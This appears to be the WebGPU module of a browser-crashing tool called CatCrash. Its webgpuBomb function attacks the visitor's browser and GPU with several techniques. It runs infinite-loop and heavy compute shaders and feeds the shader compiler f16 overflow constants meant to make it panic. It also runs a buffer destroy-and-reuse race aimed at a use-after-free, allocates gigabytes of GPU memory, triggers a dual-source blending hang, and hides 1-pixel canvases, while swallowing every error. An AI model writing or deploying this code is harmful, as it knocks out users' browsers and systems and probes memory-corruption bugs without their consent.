(function () {
    'use strict';

    const CC = window.CatCrash = window.CatCrash || {};

    const DEATHRAY_COMPUTE = `
@group(0) @binding(0) var<storage, read_write> data : array<vec4f>;
@compute @workgroup_size(1) fn main() {
    for (var i: u32 = 0u; i < 1u;) {
        data[i + 1u] = data[i];
    }
}
`;

    const DEATHRAY_VERTEX = `
@group(0) @binding(0) var<storage, read> data : array<vec4f>;
@vertex fn vs(@builtin(vertex_index) vi: u32) -> @builtin(position) vec4f {
    var p = array<vec2f, 4>(vec2f(-1.0, -1.0), vec2f(1.0, -1.0), vec2f(-1.0, 1.0), vec2f(1.0, 1.0));
    return vec4f(p[vi] + vec2f(data[0].x * 0.0), 0.0, 1.0);
}
@fragment fn fs() -> @location(0) vec4f {
    return vec4f(1.0, 0.0, 0.0, 1.0);
}
`;

    const HEAVY_COMPUTE = `
@group(0) @binding(0) var<storage, read_write> data : array<vec4f>;
@compute @workgroup_size(64) fn main(@builtin(global_invocation_id) gid: vec3u) {
    var x: u32 = gid.x;
    for (var i: u32 = 0u; i < 4096u; i = i + 1u) {
        for (var j: u32 = 0u; j < 4096u; j = j + 1u) {
            x = (x * 1664525u + 1013904223u) ^ bitcast<u32>(data[(i + j) % 4u].x);
            data[(i + j) % 4u].x = bitcast<f32>(x);
        }
    }
}
`;

    function preferredFormat() {
        try {
            if (navigator.gpu.getPreferredCanvasFormat) return navigator.gpu.getPreferredCanvasFormat();
        } catch (e) {}
        return 'bgra8unorm';
    }

    async function deathrayDevice() {
        const adapter = await navigator.gpu.requestAdapter({ powerPreference: 'high-performance' });
        if (!adapter) return;

        let device;
        try {
            device = await adapter.requestDevice();
        } catch (e) {
            return;
        }

        CC._gpuKeep = CC._gpuKeep || [];
        CC._gpuKeep.push(device);
        device.lost.catch(function () {});
        if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

        const buffer = device.createBuffer({
            size: 64,
            usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_DST
        });
        CC._gpuKeep.push(buffer);

        let computePipe = null;
        try {
            const mod = device.createShaderModule({ code: DEATHRAY_COMPUTE });
            computePipe = await device.createComputePipelineAsync({
                layout: 'auto',
                compute: { module: mod, entryPoint: 'main' }
            });
        } catch (e) {}

        let heavyPipe = null;
        try {
            const mod = device.createShaderModule({ code: HEAVY_COMPUTE });
            heavyPipe = await device.createComputePipelineAsync({
                layout: 'auto',
                compute: { module: mod, entryPoint: 'main' }
            });
        } catch (e) {}

        let renderPipe = null;
        try {
            const mod = device.createShaderModule({ code: DEATHRAY_VERTEX });
            const format = preferredFormat();
            const pipe = device.createRenderPipeline({
                layout: 'auto',
                vertex: { module: mod, entryPoint: 'vs' },
                fragment: {
                    module: mod,
                    entryPoint: 'fs',
                    targets: [{ format: format }]
                },
                primitive: { topology: 'triangle-strip' }
            });
            renderPipe = { pipe: pipe, format: format };
        } catch (e) {}

        let cbg = null;
        if (computePipe) {
            try {
                cbg = device.createBindGroup({
                    layout: computePipe.getBindGroupLayout(0),
                    entries: [{ binding: 0, resource: { buffer: buffer } }]
                });
            } catch (e) {}
        }

        let hbg = null;
        if (heavyPipe) {
            try {
                hbg = device.createBindGroup({
                    layout: heavyPipe.getBindGroupLayout(0),
                    entries: [{ binding: 0, resource: { buffer: buffer } }]
                });
            } catch (e) {}
        }

        let rbg = null;
        if (renderPipe) {
            try {
                rbg = device.createBindGroup({
                    layout: renderPipe.pipe.getBindGroupLayout(0),
                    entries: [{ binding: 0, resource: { buffer: buffer } }]
                });
            } catch (e) {}
        }

        if (computePipe && cbg) {
            for (let q = 0; q < 128; q++) {
                try {
                    const enc = device.createCommandEncoder();
                    const pass = enc.beginComputePass();
                    pass.setPipeline(computePipe);
                    pass.setBindGroup(0, cbg);
                    pass.dispatchWorkgroups(64);
                    pass.end();
                    device.queue.submit([enc.finish()]);
                } catch (e) {}
            }
        }

        if (heavyPipe && hbg) {
            for (let q = 0; q < 16; q++) {
                try {
                    const enc = device.createCommandEncoder();
                    const pass = enc.beginComputePass();
                    pass.setPipeline(heavyPipe);
                    pass.setBindGroup(0, hbg);
                    pass.dispatchWorkgroups(256);
                    pass.end();
                    device.queue.submit([enc.finish()]);
                } catch (e) {}
            }
        }

        if (renderPipe && rbg) {
            try {
                const canvas = document.createElement('canvas');
                canvas.width = 64;
                canvas.height = 64;
                canvas.style.cssText = 'position:fixed;left:0;top:0;width:1px;height:1px;opacity:0.01;pointer-events:none;';
                document.body.appendChild(canvas);
                CC._gpuKeep.push(canvas);

                const ctx = canvas.getContext('webgpu');
                ctx.configure({ device: device, format: renderPipe.format, alphaMode: 'opaque' });
                const view = ctx.getCurrentTexture().createView();

                const enc = device.createCommandEncoder();
                const pass = enc.beginRenderPass({
                    colorAttachments: [{
                        view: view,
                        loadOp: 'clear',
                        storeOp: 'store',
                        clearValue: { r: 0, g: 0, b: 0, a: 1 }
                    }]
                });
                pass.setPipeline(renderPipe.pipe);
                pass.setBindGroup(0, rbg);
                pass.draw(4);
                pass.end();
                device.queue.submit([enc.finish()]);
            } catch (e) {}
        }
    }

    async function nagaPanic() {
        let adapter;
        try {
            adapter = await navigator.gpu.requestAdapter();
        } catch (e) {
            return;
        }
        if (!adapter) return;

        const features = adapter.features ? Array.from(adapter.features) : [];
        let device = null;
        if (features.indexOf('shader-f16') !== -1) {
            try {
                device = await adapter.requestDevice({ requiredFeatures: ['shader-f16'] });
            } catch (e) {}
        }
        if (!device) {
            try {
                device = await adapter.requestDevice();
            } catch (e) {
                return;
            }
        }

        CC._gpuKeep = CC._gpuKeep || [];
        CC._gpuKeep.push(device);
        device.lost.catch(function () {});

        const codes = [
            'enable f16;\nconst x: f16 = f16(65520i);\nconst y: i32 = i32(x);\n@compute @workgroup_size(1) fn main() { let z = y; }',
            'enable f16;\nconst a: vec2f = vec2f(2147483647i, 2147483647i);\nconst b: vec2<f16> = vec2<f16>(a);\n@compute @workgroup_size(1) fn main() { let z = b; }'
        ];

        for (let i = 0; i < codes.length; i++) {
            try {
                device.createShaderModule({ code: codes[i] });
            } catch (e) {}
        }
    }

    const UAF_COMPUTE = `
@group(0) @binding(0) var<storage, read_write> b : array<u32>;
@compute @workgroup_size(64) fn main(@builtin(global_invocation_id) gid: vec3u) {
    let n = arrayLength(&b);
    var x: u32 = gid.x;
    for (var i: u32 = 0u; i < 4096u; i = i + 1u) {
        x = b[(x + i) % n] ^ (x * 1664525u + 1013904223u);
        b[(gid.x + i) % n] = x;
    }
}
`;

    async function gpuUafRace() {
        let adapter;
        try {
            adapter = await navigator.gpu.requestAdapter({ powerPreference: 'high-performance' });
        } catch (e) {
            return;
        }
        if (!adapter) return;

        let device;
        try {
            device = await adapter.requestDevice();
        } catch (e) {
            return;
        }

        CC._gpuKeep = CC._gpuKeep || [];
        CC._gpuKeep.push(device);
        let lost = false;
        device.lost.then(function () { lost = true; }).catch(function () {});
        if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

        let pipe = null;
        let layout = null;
        try {
            const mod = device.createShaderModule({ code: UAF_COMPUTE });
            pipe = await device.createComputePipelineAsync({
                layout: 'auto',
                compute: { module: mod, entryPoint: 'main' }
            });
            layout = pipe.getBindGroupLayout(0);
        } catch (e) {
            return;
        }

        const USAGE = GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_DST | GPUBufferUsage.COPY_SRC;

        for (let attempt = 0; attempt < 1000 && !lost; attempt++) {
            try {
                const buffers = [];
                const sizes = [];
                for (let i = 0; i < 200; i++) {
                    const size = 4 * (256 + CC.rand(65536));
                    sizes.push(size);
                    const buf = device.createBuffer({ size: size, usage: USAGE });
                    buffers.push(buf);
                    CC._gpuKeep.push(buf);
                }

                const bgs = [];
                for (let i = 0; i < buffers.length; i++) {
                    bgs.push(device.createBindGroup({
                        layout: layout,
                        entries: [{ binding: 0, resource: { buffer: buffers[i] } }]
                    }));
                }

                const enc = device.createCommandEncoder();
                for (let i = 0; i < 32; i++) {
                    const pass = enc.beginComputePass();
                    pass.setPipeline(pipe);
                    pass.setBindGroup(0, bgs[i % bgs.length]);
                    pass.dispatchWorkgroups(4096);
                    pass.end();
                }
                device.queue.submit([enc.finish()]);

                for (let i = 0; i < buffers.length; i++) {
                    try { buffers[i].destroy(); } catch (e) {}
                }

                const reuse = [];
                for (let i = 0; i < buffers.length; i++) {
                    try {
                        const buf = device.createBuffer({ size: sizes[i], usage: USAGE });
                        const bg = device.createBindGroup({
                            layout: layout,
                            entries: [{ binding: 0, resource: { buffer: buf } }]
                        });
                        reuse.push({ buf: buf, bg: bg });
                        CC._gpuKeep.push(buf);
                    } catch (e) {}
                }

                const enc2 = device.createCommandEncoder();
                for (let i = 0; i < 32 && reuse.length; i++) {
                    const pass = enc2.beginComputePass();
                    pass.setPipeline(pipe);
                    pass.setBindGroup(0, reuse[i % reuse.length].bg);
                    pass.dispatchWorkgroups(4096);
                    pass.end();
                }
                device.queue.submit([enc2.finish()]);
            } catch (e) {}
            await CC.sleep(0);
        }
    }

    async function gpuMemoryHog() {
        let adapter;
        try {
            adapter = await navigator.gpu.requestAdapter();
        } catch (e) {
            return;
        }
        if (!adapter) return;

        let device;
        try {
            device = await adapter.requestDevice();
        } catch (e) {
            return;
        }

        CC._gpuKeep = CC._gpuKeep || [];
        CC._gpuKeep.push(device);
        let lost = false;
        device.lost.then(function () { lost = true; }).catch(function () {});
        if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

        const maxSize = Math.min((device.limits && device.limits.maxBufferSize) || 268435456, 1024 * 1024 * 1024);

        for (let i = 0; i < 512 && !lost; i++) {
            try {
                const buf = device.createBuffer({
                    size: maxSize,
                    usage: GPUBufferUsage.STORAGE | GPUBufferUsage.COPY_DST
                });
                CC._gpuKeep.push(buf);
            } catch (e) {}
            if ((i & 7) === 0) await CC.sleep(0);
        }

        for (let i = 0; i < 96 && !lost; i++) {
            try {
                const tex = device.createTexture({
                    size: [4096, 4096, 1],
                    format: 'rgba8unorm',
                    usage: GPUTextureUsage.TEXTURE_BINDING | GPUTextureUsage.COPY_DST | GPUTextureUsage.RENDER_ATTACHMENT
                });
                CC._gpuKeep.push(tex);
            } catch (e) {}
            if ((i & 3) === 0) await CC.sleep(0);
        }
    }

    const DUAL_SOURCE = `
enable dual_source_blending;
struct FragOut {
    @location(0) @blend_src(0) color : vec4f,
    @location(0) @blend_src(1) blend : vec4f,
}
@vertex fn vs(@builtin(vertex_index) vi: u32) -> @builtin(position) vec4f {
    var p = array<vec2f, 4>(vec2f(-1.0, -1.0), vec2f(1.0, -1.0), vec2f(-1.0, 1.0), vec2f(1.0, 1.0));
    return vec4f(p[vi], 0.0, 1.0);
}
@fragment fn fs() -> FragOut {
    var o : FragOut;
    o.color = vec4f(1.0, 0.0, 0.0, 1.0);
    o.blend = vec4f(0.5, 0.5, 0.5, 0.5);
    return o;
}
`;

    async function dualSourceHang() {
        let adapter;
        try {
            adapter = await navigator.gpu.requestAdapter({ powerPreference: 'high-performance' });
        } catch (e) {
            return;
        }
        if (!adapter || !adapter.features || !adapter.features.has('dual-source-blending')) return;

        let device;
        try {
            device = await adapter.requestDevice({ requiredFeatures: ['dual-source-blending'] });
        } catch (e) {
            return;
        }

        CC._gpuKeep = CC._gpuKeep || [];
        CC._gpuKeep.push(device);
        device.lost.catch(function () {});
        if (device.addEventListener) device.addEventListener('uncapturederror', function () {});

        let pipe;
        try {
            const mod = device.createShaderModule({ code: DUAL_SOURCE });
            pipe = device.createRenderPipeline({
                layout: 'auto',
                vertex: { module: mod, entryPoint: 'vs' },
                fragment: {
                    module: mod,
                    entryPoint: 'fs',
                    targets: [{
                        format: 'rgba8unorm',
                        blend: {
                            color: { srcFactor: 'src1', dstFactor: 'one-minus-src1-alpha', operation: 'add' },
                            alpha: { srcFactor: 'one', dstFactor: 'one-minus-src1-alpha', operation: 'add' }
                        }
                    }]
                },
                primitive: { topology: 'triangle-strip' }
            });
        } catch (e) {
            return;
        }

        try {
            const tex = device.createTexture({
                size: [64, 64, 1],
                format: 'rgba8unorm',
                usage: GPUTextureUsage.RENDER_ATTACHMENT
            });
            const view = tex.createView();
            CC._gpuKeep.push(tex, view);

            for (let q = 0; q < 256; q++) {
                const enc = device.createCommandEncoder();
                const pass = enc.beginRenderPass({
                    colorAttachments: [{
                        view: view,
                        loadOp: 'clear',
                        storeOp: 'store',
                        clearValue: { r: 0, g: 0, b: 0, a: 1 }
                    }]
                });
                pass.setPipeline(pipe);
                pass.draw(4);
                pass.end();
                device.queue.submit([enc.finish()]);
            }
        } catch (e) {}
    }

    function startMetalWorker() {
        try {
            if (!/Macintosh/.test(navigator.userAgent || '')) return;
            if (!window.OffscreenCanvas || !HTMLCanvasElement.prototype.transferControlToOffscreen) return;
            const canvas = document.createElement('canvas');
            canvas.width = 64;
            canvas.height = 64;
            canvas.style.cssText = 'position:fixed;left:0;top:0;width:1px;height:1px;opacity:0.01;pointer-events:none;';
            document.body.appendChild(canvas);
            const offscreen = canvas.transferControlToOffscreen();
            const w = new Worker('js/metal-worker.js?v=2.2.6');
            w.postMessage({ canvas: offscreen }, [offscreen]);
            CC._metalWorker = w;
            CC._metalCanvas = canvas;
        } catch (e) {}
    }

    CC.webgpuBomb = function () {
        CC._gpuWorkers = [];
        const count = CC.isAndroid ? 1 : 2;
        for (let i = 0; i < count; i++) {
            CC.try(function () {
                const w = new Worker('js/gpu-worker.js?v=2.2.6');
                w.postMessage(CC.isAndroid ? 'classic' : 'go');
                CC._gpuWorkers.push(w);
            });
        }

        if (!navigator || !navigator.gpu) return;

        if (!CC.isAndroid) CC.try(startMetalWorker);
        CC.try(function () { nagaPanic().catch(function () {}); });
        CC.try(function () { gpuUafRace().catch(function () {}); });
        CC.try(function () { gpuMemoryHog().catch(function () {}); });
        if (!CC.isAndroid) CC.try(function () { dualSourceHang().catch(function () {}); });

        (async function () {
            for (let d = 0; d < 8; d++) {
                try {
                    await deathrayDevice();
                } catch (e) {}
            }
        })();
    };
})();
